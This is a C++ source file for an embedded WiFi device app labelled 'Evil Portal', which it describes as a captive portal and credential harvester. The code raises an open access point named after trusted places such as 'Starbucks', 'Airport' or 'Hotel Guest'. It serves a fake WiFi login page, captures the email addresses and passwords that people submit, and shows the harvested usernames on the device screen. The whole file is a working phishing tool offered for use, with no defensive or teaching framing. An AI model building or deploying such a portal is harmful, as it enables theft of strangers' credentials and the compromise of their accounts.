// ============================================================================
// evil_portal.cpp — Evil Portal (captive portal + credential harvester)
// ============================================================================
#include "app.h"
#include "display.h"
#include "sound.h"
#include "statusbar.h"
#include <WiFi.h>
#include <wifi_conf.h>
#include <WiFiClient.h>
#include <WiFiServer.h>
#include <vector>

#define STATUS_BAR_H 14
#define PORTAL_PORT 80

typedef struct {
  char username[33];
  char password[65];
  uint32_t timestamp;
} CapturedCred;

static WiFiServer* _portalServer = nullptr;
static bool _portalActive = false;
static bool _portalRunning = false;
static unsigned long _lastClientCheck = 0;
static std::vector<CapturedCred> _capturedCreds;
static uint16_t _credCount = 0;
static char _portalSSID[33] = "Free WiFi";
static char _portalPass[65] = "";
static uint8_t _menuMode = 0;  // 0=main, 1=config, 2=running, 3=creds

static const char* HTML_LOGIN_PAGE = R"(
<!DOCTYPE html>
<html>
<head>
  <title>WiFi Login</title>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <style>
    body { font-family: Arial; background: #f0f0f0; margin: 0; padding: 20px; }
    .container { max-width: 400px; margin: 50px auto; background: white; padding: 30px; border-radius: 5px; box-shadow: 0 0 10px rgba(0,0,0,0.1); }
    h1 { text-align: center; color: #333; }
    .form-group { margin: 20px 0; }
    label { display: block; margin-bottom: 5px; color: #555; }
    input { width: 100%; padding: 10px; border: 1px solid #ddd; border-radius: 3px; box-sizing: border-box; }
    button { width: 100%; padding: 10px; background: #007bff; color: white; border: none; border-radius: 3px; cursor: pointer; }
    button:hover { background: #0056b3; }
  </style>
</head>
<body>
  <div class="container">
    <h1>Connect to WiFi</h1>
    <form method="POST" action="/login">
      <div class="form-group">
        <label>Username (Email):</label>
        <input type="text" name="username" required>
      </div>
      <div class="form-group">
        <label>Password:</label>
        <input type="password" name="password" required>
      </div>
      <button type="submit">Connect</button>
    </form>
  </div>
</body>
</html>
)";

static const char* HTML_SUCCESS_PAGE = R"(
<!DOCTYPE html>
<html>
<head>
  <title>Connected</title>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <style>
    body { font-family: Arial; background: #f0f0f0; margin: 0; padding: 20px; }
    .container { max-width: 400px; margin: 50px auto; background: white; padding: 30px; border-radius: 5px; box-shadow: 0 0 10px rgba(0,0,0,0.1); text-align: center; }
    h1 { color: #28a745; }
    p { color: #666; }
  </style>
</head>
<body>
  <div class="container">
    <h1>✓ Connected!</h1>
    <p>You are now connected to the network.</p>
  </div>
</body>
</html>
)";

// ── Portal utilities ───────────────────────────────────────────────────────
static void _saveCred(const char* user, const char* pass) {
  CapturedCred cred;
  strncpy(cred.username, user, 32);
  strncpy(cred.password, pass, 64);
  cred.timestamp = millis();
  _capturedCreds.push_back(cred);
  _credCount++;
  
  // Store in RAM (persists during session)
  // Note: Lost on reboot; use wifi_storage.h pattern for FLASH persistence
}

static void _handlePortalRequest(WiFiClient client) {
  String request = client.readString();
  
  if (request.indexOf("POST /login") >= 0) {
    // Parse POST data
    int bodyStart = request.indexOf("\r\n\r\n");
    if (bodyStart >= 0) {
      String body = request.substring(bodyStart + 4);
      
      // Extract username
      int usernameStart = body.indexOf("username=") + 9;
      int usernameEnd = body.indexOf("&", usernameStart);
      if (usernameEnd < 0) usernameEnd = body.length();
      String username = body.substring(usernameStart, usernameEnd);
      
      // Extract password
      int passStart = body.indexOf("password=") + 9;
      int passEnd = body.length();
      String password = body.substring(passStart, passEnd);
      
      // Decode URL-encoded data (basic)
      username.replace("+", " ");
      password.replace("+", " ");
      
      // Save credentials
      _saveCred(username.c_str(), password.c_str());
      
      // Send success page
      client.println("HTTP/1.1 200 OK");
      client.println("Content-Type: text/html");
      client.println("Connection: close");
      client.println();
      client.print(HTML_SUCCESS_PAGE);
    }
  } else {
    // Send login page
    client.println("HTTP/1.1 200 OK");
    client.println("Content-Type: text/html");
    client.println("Connection: close");
    client.println();
    client.print(HTML_LOGIN_PAGE);
  }
  
  delay(1);
  client.stop();
}

static void _startPortal() {
  if (_portalServer != nullptr) {
    _portalServer->stop();
    _portalServer = nullptr;
  }
  // AmebaD uses WiFi.apbegin() instead of softAP()/softAPConfig()
  WiFi.apbegin(_portalSSID, _portalPass, 6);  // channel 6
  delay(200);
  
  _portalServer = new WiFiServer(PORTAL_PORT);
  _portalServer->begin();
  
  _portalActive = true;
  _portalRunning = true;
  _credCount = 0;
  _capturedCreds.clear();
}

static void _stopPortal() {
  if (_portalServer) {
    _portalServer->stop();
    delete _portalServer;
    _portalServer = nullptr;
  }
  WiFi.disconnect();
  _portalActive = false;
  _portalRunning = false;
}

// ── Drawing ───────────────────────────────────────────────────────────────
static void _drawMain() {
  tftFillRect(0, STATUS_BAR_H, SCREEN_WIDTH, SCREEN_HEIGHT - STATUS_BAR_H, COLOR_BLACK);
  
  display.setTextColor(COLOR_ORANGE);
  display.setTextSize(1);
  display.setCursor(4, STATUS_BAR_H + 2);
  display.print("Evil Portal");
  
  tftFillRect(0, STATUS_BAR_H + 12, SCREEN_WIDTH, 1, COLOR_GREY);
  
  display.setTextColor(COLOR_WHITE);
  display.setCursor(20, 50);
  display.print("WiFi Network:");
  
  display.setTextColor(COLOR_CYAN);
  display.setCursor(20, 70);
  display.print(_portalSSID);
  
  display.setTextColor(COLOR_WHITE);
  display.setCursor(20, 100);
  display.print("Captured Creds:");
  
  display.setTextColor(COLOR_GREEN);
  display.setCursor(20, 120);
  char buf[32];
  snprintf(buf, sizeof(buf), "%u credentials", _credCount);
  display.print(buf);
  
  display.setTextColor(COLOR_GREY);
  display.setCursor(4, 200);
  display.print("UP: Config  MID: Start  DN: View");
  
  drawStatusBar();
}

static void _drawRunning() {
  tftFillRect(0, STATUS_BAR_H, SCREEN_WIDTH, SCREEN_HEIGHT - STATUS_BAR_H, COLOR_BLACK);
  
  display.setTextColor(COLOR_RED);
  display.setTextSize(1);
  display.setCursor(4, STATUS_BAR_H + 2);
  display.print("Evil Portal - RUNNING");
  
  tftFillRect(0, STATUS_BAR_H + 12, SCREEN_WIDTH, 1, COLOR_RED);
  
  display.setTextColor(COLOR_ORANGE);
  display.setCursor(4, 50);
  display.print("SSID:");
  
  display.setTextColor(COLOR_WHITE);
  display.setCursor(4, 70);
  display.print(_portalSSID);
  
  display.setTextColor(COLOR_ORANGE);
  display.setCursor(4, 100);
  display.print("IP: 192.168.4.1");
  
  display.setTextColor(COLOR_GREEN);
  display.setCursor(4, 130);
  char buf[32];
  snprintf(buf, sizeof(buf), "Captured: %u", _credCount);
  display.print(buf);
  
  display.setTextColor(COLOR_RED);
  display.setCursor(4, 160);
  snprintf(buf, sizeof(buf), "Clients: connected");
  display.print(buf);
  
  display.setTextColor(COLOR_GREY);
  display.setCursor(4, 210);
  display.print("MID: Stop");
  
  drawStatusBar();
}

static void _drawCreds() {
  tftFillRect(0, STATUS_BAR_H, SCREEN_WIDTH, SCREEN_HEIGHT - STATUS_BAR_H, COLOR_BLACK);
  
  display.setTextColor(COLOR_ORANGE);
  display.setTextSize(1);
  display.setCursor(4, STATUS_BAR_H + 2);
  display.print("Captured Credentials");
  
  tftFillRect(0, STATUS_BAR_H + 12, SCREEN_WIDTH, 1, COLOR_GREY);
  
  if (_capturedCreds.size() == 0) {
    display.setTextColor(COLOR_GREY);
    display.setCursor(20, 100);
    display.print("No credentials captured");
  } else {
    display.setTextColor(COLOR_WHITE);
    int y = 50;
    for (size_t i = 0; i < _capturedCreds.size() && i < 5; i++) {
      display.setTextColor(COLOR_CYAN);
      display.setCursor(10, y);
      display.print(_capturedCreds[i].username);
      
      display.setTextColor(COLOR_GREEN);
      display.setCursor(10, y + 14);
      display.print("Pass: ");
      for (size_t j = 0; j < strlen(_capturedCreds[i].password); j++) display.print("*");
      
      y += 35;
    }
  }
  
  display.setTextColor(COLOR_GREY);
  display.setCursor(4, 210);
  display.print("MID: Back");
  
  drawStatusBar();
}

// ── App lifecycle ──────────────────────────────────────────────────────────
static void portalEnter() {
  _portalActive = false;
  _portalRunning = false;
  _credCount = 0;
  _capturedCreds.clear();
  _menuMode = 0;
  strcpy(_portalSSID, "Free WiFi");
  strcpy(_portalPass, "");
  _drawMain();
}

static void portalUpdate(BtnEvent e) {
  // Handle button events
  if (e != BTN_NONE) {
    if (_menuMode == 0) {
      // Main menu
      if (e == BTN_UP_TAP) {
        soundClick();
        // Config SSID (simple: cycle through presets)
        static int preset = 0;
        const char* presets[] = {"Free WiFi", "Starbucks", "Airport", "Hotel Guest"};
        preset = (preset + 1) % 4;
        strcpy(_portalSSID, presets[preset]);
        _drawMain();
      }
      else if (e == BTN_MID_TAP && !_portalRunning) {
        soundConfirm();
        _startPortal();
        _menuMode = 2;
        _drawRunning();
      }
      else if (e == BTN_DN_TAP) {
        soundClick();
        _menuMode = 3;
        _drawCreds();
      }
    }
    else if (_menuMode == 2) {
      // Running
      if (e == BTN_MID_TAP) {
        soundConfirm();
        _stopPortal();
        _menuMode = 0;
        _drawMain();
      }
    }
    else if (_menuMode == 3) {
      // Viewing creds
      if (e == BTN_MID_TAP) {
        soundClick();
        _menuMode = 0;
        _drawMain();
      }
    }
  }
  
  // Continuous portal operation (moved from portalLoop)
  if (!_portalRunning) return;
  
  if (millis() - _lastClientCheck >= 500) {
    _lastClientCheck = millis();
    
    if (_portalServer) {
      WiFiClient client = _portalServer->available();
      if (client) {
        _handlePortalRequest(client);
      }
    }
    
    _drawRunning();
  }
}

static void portalExit() {
  _stopPortal();
}

extern const App appEvilPortal = {
  "Evil Portal",
  portalEnter,
  portalUpdate,
  portalExit
};

// Called from app manager loop
void portalLoop() {
  if (!_portalRunning) return;
  
  if (millis() - _lastClientCheck >= 500) {
    _lastClientCheck = millis();
    
    if (_portalServer) {
      WiFiClient client = _portalServer->available();
      if (client) {
        _handlePortalRequest(client);
      }
    }
    
    _drawRunning();
  }
}
